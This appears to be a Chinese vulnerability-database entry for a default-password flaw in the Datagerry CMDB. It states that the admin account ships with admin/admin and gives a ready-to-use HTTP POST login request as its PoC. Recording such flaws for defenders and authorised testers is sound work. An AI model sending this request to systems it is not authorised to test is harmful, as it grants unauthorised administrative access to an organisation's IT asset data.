---
title: Datagerry /rest/auth/login 默认口令漏洞
cve: ''
severity: 严重
type: 默认口令
vendor: becon
product: Datagerry
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/JrOMwy_4-VqdOanKKMEqVOrQm-NH-XHn1i8Kyv3ah08nAZ1gGyGg0DvgtaZzl_j0LwdDE7xrRPRaU6qtsZ60jkfr5A-uUVKq
references:
- https://s4e.io/tools/datagerry-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/datagerry/datagerry-default-login.yaml
- https://community.datagerry.com/t/dev-version-no-default-login-admin-possible/712
- https://docs.datagerry.com/en/latest/management/authentication.html
- https://github.com/Nriver/wy876-POC
---

# Datagerry /rest/auth/login 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JrOMwy_4-VqdOanKKMEqVOrQm-NH-XHn1i8Kyv3ah08nAZ1gGyGg0DvgtaZzl_j0LwdDE7xrRPRaU6qtsZ60jkfr5A-uUVKq) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：默认口令
- **影响产品**：Datagerry
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

Datagerry 是一款开源的 CMDB（配置管理数据库）平台，专为 IT 资产管理和基础设施监控设计。该产品提供全面的 IT 资产管理功能，包括自动发现、资产关系映射、配置项管理、变更追踪、工作流管理等核心模块。Datagerry 采用 RESTful API 架构，支持多种数据源集成（LDAP、SNMP、API），提供可视化仪表板和报表功能，广泛应用于企业 IT 运维、资产管理、服务管理和合规审计等场景。Datagerry 的 /rest/auth/login 接口存在默认口令漏洞，系统使用了预设的默认管理员凭证（用户名 admin，密码 admin），攻击者可直接使用这些凭据登录系统，获取管理权限。

## PoC

```http
POST /rest/auth/login HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 40
User-Agent: Mozilla/5.0 (X11; Linux i686; rv:1.9.6.20) Gecko/ Firefox/3.6.15
Connection: close
Accept-Encoding: gzip

{"user_name":"admin","password":"admin"}
```

独立文件：[`pocs/2026/2026_datagerry-rest-auth-login-默认口令漏洞.http`](../../pocs/2026/2026_datagerry-rest-auth-login-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://s4e.io/tools/datagerry-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/datagerry/datagerry-default-login.yaml
- https://community.datagerry.com/t/dev-version-no-default-login-admin-possible/712
- https://docs.datagerry.com/en/latest/management/authentication.html
- https://github.com/Nriver/wy876-POC
